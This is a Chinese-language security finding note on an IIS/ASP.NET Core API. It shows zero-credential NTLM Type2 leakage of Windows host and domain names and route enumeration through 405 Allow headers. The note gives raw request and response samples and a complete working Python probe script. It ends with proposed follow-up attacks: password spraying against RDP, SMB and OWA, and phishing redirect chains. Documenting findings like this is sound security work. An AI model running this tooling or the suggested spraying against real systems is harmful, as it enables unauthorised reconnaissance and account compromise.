# IIS10/ARR + ASP.NET Core：NTLM Type2 主机身份泄露 + 405 Allow 路由枚举

## 结论
- `/prod-api` 前缀（IIS10 + ARR 反代到 ASP.NET Core Identity）挂在 Windows 集成认证上。
- `X-Requested-With: XMLHttpRequest` 把 302 登录跳转翻成 401 挑战 → 零凭据可拿 NTLM Type2。
- Type2 的 AV_PAIR 直接给出 Windows 主机名 / NetBIOS 域名 / DNS 名 / 时间戳。
- 405 + Allow 在鉴权之前返回 → 零凭据枚举真实路由与方法集。
- 匿名/guest Type3 全部 401，**不是**鉴权绕过，定级 low（信息泄露）。

## 实测样本（脱敏前的原始形态，供对照）
```
GET /prod-api/api/v1/users/me HTTP/1.1
Host: <品牌域>
X-Requested-With: XMLHttpRequest
Connection: close

HTTP/1.1 401 Unauthorized
Content-Length: 0
WWW-Authenticate: Negotiate
WWW-Authenticate: NTLM
WWW-Authenticate: Negotiate
WWW-Authenticate: NTLM
Location: https://<品牌域>/Identity/Account/Login?ReturnUrl=%2Fapi%2Fv1%2Fusers%2Fme
```
去掉 `X-Requested-With` → `302 Found` + 同一 Location（二态对照）。

```
PUT /prod-api/api/v1/users/1/password/reset HTTP/1.1
Host: <品牌域>
X-Requested-With: XMLHttpRequest
Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==
Content-Length: 0

HTTP/1.1 401 Unauthorized
WWW-Authenticate: NTLM TlRMTVNTUAACAAAAHgAeADgAAAAFgoqig4i+GGAb/H8AAAAAAAAAAJgAmABWAAAACgB8TwAAAA8wADEAOQBEAEUAOABCADgALQA4ADIANgBBAC0ANwACAB4AMAAxADkARABFADgAQgA4AC0AOAAyADYAQQAtADcAAQAeADAAMQA5AEQARQA4AEIAOAAtADgAMgA2AEEALQA3AAQAHgAwADEAOQBkAGUAOABiADgALQA4ADIANgBhAC0ANwADAB4AMAAxADkAZABlADgAYgA4AC0AOAAyADYAYQAtADcABwAIAKF4v64Gbd0BAAAAAA==
```
解析结果（本条实测环境）：
```json
{
  "message_type": 2,
  "challenge": "8388be18601bfc7f",
  "av_pairs": {
    "MsvAvNbDomainName":   "<REDACTED_HOST>",
    "MsvAvNbComputerName": "<REDACTED_HOST>",
    "MsvAvDnsDomainName":  "<REDACTED_HOST>",
    "MsvAvDnsComputerName":"<REDACTED_HOST>",
    "MsvAvTimestamp":      "a178bfae066ddd01"
  }
}
```

```
POST /prod-api/api/v1/users/me  (空 body, 无 XHR)
HTTP/1.1 405 Method Not Allowed
Allow: DELETE, GET, PUT

POST /prod-api/api/v1/menus/routes
HTTP/1.1 405 Method Not Allowed
Allow: DELETE, GET, PATCH, PUT

POST /prod-api/api/v1/auth/refresh-token
HTTP/1.1 405 Method Not Allowed
Allow: GET

POST /prod-api/api/v1/nosuchxyz9        ← 负控
HTTP/1.1 404 Not Found
Content-Length: 0
```

## 判据
1. 同一 URL 有/无 `X-Requested-With: XMLHttpRequest` 呈现 302/401 二态 → 集成认证面成立。
2. `WWW-Authenticate` 同时出现 `Negotiate` 与 `NTLM` → Windows 集成认证（不是 Bearer/Basic）。
3. Type1 单发能换回 Type2，且 AV_PAIR 含 id=1/2/3/4 → 主机身份泄露成立。
4. 405 + Allow 且随机路径 404 → 路由枚举成立；随机路径也 405 则是统一拦截层，不成立。
5. 匿名/guest Type3 返回 401 且无 Set-Cookie → 无鉴权绕过，只作 info-leak。

## 脚本
见同目录 `ntlm_type2_leak_probe.py`（raw TLS，SNI 与 Host 解耦；内置 Type2 AV_PAIR 解析、405 Allow 枚举与负控）。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ntlm_type2_leak_probe.py
IIS10/ARR + ASP.NET Core 生产 API 零凭据侦察：
  1) X-Requested-With: XMLHttpRequest 把 Identity 的 302 翻成 401 + WWW-Authenticate: Negotiate/NTLM
  2) 单发 NTLM Type1 -> 拿 Type2，解析 AV_PAIR 得到 Windows 主机名 / NetBIOS 域名 / DNS 名 / 时间戳
  3) 非 Allow 方法 -> 405 + Allow，零凭据枚举真实路由与方法集

用法:
  python ntlm_type2_leak_probe.py <IP> <SNI> <HOST> [--prefix /prod-api] [--paths a,b,c]
"""
import base64
import json
import socket
import ssl
import sys

TYPE1 = "TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw=="

AV_NAMES = {
    0: "MsvAvEOL",
    1: "MsvAvNbComputerName",
    2: "MsvAvNbDomainName",
    3: "MsvAvDnsComputerName",
    4: "MsvAvDnsDomainName",
    5: "MsvAvDnsTreeName",
    6: "MsvAvFlags",
    7: "MsvAvTimestamp",
    8: "MsvAvSingleHost",
    9: "MsvAvTargetName",
    10: "MsvAvChannelBindings",
}

DEFAULT_PATHS = [
    "/api/v1/users/me",
    "/api/v1/users/page",
    "/api/v1/roles/page",
    "/api/v1/menus/routes",
    "/api/v1/auth/refresh-token",
]


def http(ip, sni, host, method="GET", path="/", headers=None, body=b"", timeout=15):
    """raw TLS + HTTP/1.1，SNI 与 Host 解耦（requests 做不到这一点）。"""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((ip, 443), timeout=timeout)
    s = ctx.wrap_socket(raw, server_hostname=sni)
    try:
        h = {
            "Host": host,
            "Connection": "close",
            "User-Agent": "Mozilla/5.0",
            "Accept": "*/*",
        }
        if headers:
            h.update(headers)
        if body:
            h.setdefault("Content-Length", str(len(body)))
        req = "%s %s HTTP/1.1\r\n" % (method, path)
        req += "".join("%s: %s\r\n" % kv for kv in h.items()) + "\r\n"
        s.sendall(req.encode("latin-1") + body)

        buf = b""
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            buf += chunk
            if b"\r\n\r\n" in buf:
                head, rest = buf.split(b"\r\n\r\n", 1)
                m = [l for l in head.split(b"\r\n")
                     if l.lower().startswith(b"content-length:")]
                if m:
                    need = int(m[0].split(b":")[1].strip())
                    if len(rest) >= need:
                        break
                elif b"chunked" not in head.lower():
                    break
        return buf
    finally:
        try:
            s.close()
        except Exception:
            pass


def parse_response(buf):
    head, _, body = buf.partition(b"\r\n\r\n")
    lines = head.decode("latin-1").split("\r\n")
    status = lines[0] if lines else ""
    hdrs = {}
    for l in lines[1:]:
        if ":" in l:
            k, v = l.split(":", 1)
            hdrs.setdefault(k.strip().lower(), []).append(v.strip())
    return status, hdrs, body


def parse_type2(b64):
    """解 NTLM Type2（CHALLENGE_MESSAGE），按 MS-NLMP 偏移解析 AV_PAIR。"""
    d = base64.b64decode(b64)
    if d[:8] != b"NTLMSSP\x00":
        raise ValueError("not an NTLMSSP message")
    mtype = int.from_bytes(d[8:12], "little")
    if mtype != 2:
        raise ValueError("not a Type2 message (type=%d)" % mtype)
    challenge = d[24:32]
    ti_len = int.from_bytes(d[40:42], "little")
    ti_off = int.from_bytes(d[44:48], "little")
    info = d[ti_off:ti_off + ti_len]
    out = {"message_type": 2, "challenge": challenge.hex(), "av_pairs": {}}
    i = 0
    while i + 4 <= len(info):
        aid = int.from_bytes(info[i:i + 2], "little")
        alen = int.from_bytes(info[i + 2:i + 4], "little")
        val = info[i + 4:i + 4 + alen]
        name = AV_NAMES.get(aid, "AV_%d" % aid)
        if name == "MsvAvEOL":
            break
        if name in ("MsvAvNbComputerName", "MsvAvNbDomainName",
                    "MsvAvDnsComputerName", "MsvAvDnsDomainName",
                    "MsvAvDnsTreeName", "MsvAvTargetName"):
            out["av_pairs"][name] = val.decode("utf-16-le", "replace")
        else:
            out["av_pairs"][name] = val.hex()
        i += 4 + alen
    return out


def main():
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    if len(args) < 3:
        print(__doc__)
        return 1
    ip, sni, host = args[0], args[1], args[2]
    prefix = "/prod-api"
    if "--prefix" in sys.argv:
        prefix = sys.argv[sys.argv.index("--prefix") + 1]
    paths = DEFAULT_PATHS
    if "--paths" in sys.argv:
        paths = [p.strip() for p in sys.argv[sys.argv.index("--paths") + 1].split(",") if p.strip()]

    result = {"target": {"ip": ip, "sni": sni, "host": host, "prefix": prefix},
              "steps": []}

    # --- 1) 302 / 401 二态
    p = prefix + "/api/v1/users/me"
    st_plain, h_plain, _ = parse_response(http(ip, sni, host, "GET", p))
    st_xhr, h_xhr, _ = parse_response(
        http(ip, sni, host, "GET", p, {"X-Requested-With": "XMLHttpRequest"}))
    wa = h_xhr.get("www-authenticate", []) + h_plain.get("www-authenticate", [])
    has_ntlm = any(v.upper().startswith("NTLM") for v in wa)
    result["steps"].append({
        "step": "302/401 二态",
        "plain": {"status": st_plain, "location": h_plain.get("location", [])},
        "with_xhr": {"status": st_xhr, "www_authenticate": wa},
        "verdict": "NTLM 挑战面成立" if (has_ntlm and " 401 " in st_xhr) else "未命中",
    })
    print("[1] plain: %s | XHR: %s" % (st_plain, st_xhr))
    print("    WWW-Authenticate: %s" % wa)
    if not has_ntlm:
        print("    [-] 没有 NTLM 挑战，停：该前缀不是 Windows 集成认证。")
        return 0

    # --- 2) Type1 -> Type2
    st2, h2, _ = parse_response(http(
        ip, sni, host, "PUT", prefix + "/api/v1/users/1/password/reset",
        {"X-Requested-With": "XMLHttpRequest",
         "Authorization": "NTLM " + TYPE1,
         "Content-Length": "0"}))
    t2 = None
    for v in h2.get("www-authenticate", []):
        if v.upper().startswith("NTLM ") and len(v) > 20:
            t2 = v.split(" ", 1)[1].strip()
            break
    if not t2:
        print("[2] %s 没有回 Type2（检查是否被前置代理统一拦截）" % st2)
        return 0
    info = parse_type2(t2)
    result["steps"].append({"step": "NTLM Type2", "status": st2,
                            "type2_b64": t2, "parsed": info})
    print("[2] Type2 解析:")
    print(json.dumps(info, ensure_ascii=False, indent=2))

    # --- 3) 405 + Allow
    routes = []
    for pth in paths:
        st, h, _ = parse_response(
            http(ip, sni, host, "POST", prefix + pth,
                 {"Content-Type": "application/json", "Content-Length": "0"}))
        allow = h.get("allow", [])
        routes.append({"path": pth, "status": st, "allow": allow})
        print("[3] %-32s %s Allow=%s" % (pth, st, allow))
    st_n, h_n, _ = parse_response(
        http(ip, sni, host, "POST", prefix + "/api/v1/nosuchxyz9",
             {"Content-Type": "application/json", "Content-Length": "0"}))
    routes.append({"path": "/api/v1/nosuchxyz9 (neg-control)",
                   "status": st_n, "allow": h_n.get("allow", [])})
    print("[3] neg-control: %s" % st_n)
    result["steps"].append({"step": "405 Allow 枚举", "routes": routes})

    print("\n=== JSON ===")
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 后续利用方向（未验证，仅记录假设）
- 主机名/域名 → Windows 账户命名假设（`<host>\<user>`、`<domain>\<user>`），再配合 RDP/SMB/OWA 面做极小预算喷洒。
- Allow 里的 `PUT`/`PATCH`/`DELETE` 路由 → 结合 Identity 会话泄露或 CSRF 面评估；无凭据时它们仍回 302/401。
- 与同资产 Host 头反射条目（302 Location 反射任意 Host）组合，可做钓鱼跳转链。